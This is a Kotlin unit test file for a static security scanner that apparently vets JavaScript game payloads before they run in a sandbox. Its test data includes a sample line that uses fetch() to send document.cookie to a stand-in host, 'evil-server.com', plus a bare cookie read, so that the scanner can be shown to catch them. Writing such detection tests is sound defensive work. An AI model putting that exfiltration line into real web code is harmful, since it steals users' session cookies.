package com.lumi.joy

import com.lumi.joy.sandbox.StaticSecurityScanner
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class StaticSecurityScannerTest {

    private val scanner = StaticSecurityScanner()

    @Test
    fun testCleanGamePayloadPasses() {
        val cleanGame = """
            const canvas = document.getElementById('canvas');
            const ctx = canvas.getContext('2d');
            function loop() {
                ctx.fillRect(0, 0, 160, 144);
                requestAnimationFrame(loop);
            }
            requestAnimationFrame(loop);
        """.trimIndent()

        val result = scanner.scan(cleanGame)
        assertTrue(result.isClean)
        assertTrue(result.detectedViolations.isEmpty())
    }

    @Test
    fun testDetectsForbiddenFetchPattern() {
        val maliciousCode = """
            fetch('https://evil-server.com/steal?data=' + document.cookie);
        """.trimIndent()

        val result = scanner.scan(maliciousCode)
        assertFalse(result.isClean)
        assertTrue(result.detectedViolations.any { it.contains("fetch") })
    }

    @Test
    fun testDetectsForbiddenCookiePattern() {
        val maliciousCode = "const c = document.cookie;"
        val result = scanner.scan(maliciousCode)
        assertFalse(result.isClean)
    }

    @Test
    fun testSanitizeRemovesMaliciousCalls() {
        val badPayload = "fetch('https://test.com'); document.cookie;"
        val sanitized = scanner.sanitize(badPayload)
        assertFalse(sanitized.contains("document.cookie"))
    }
}
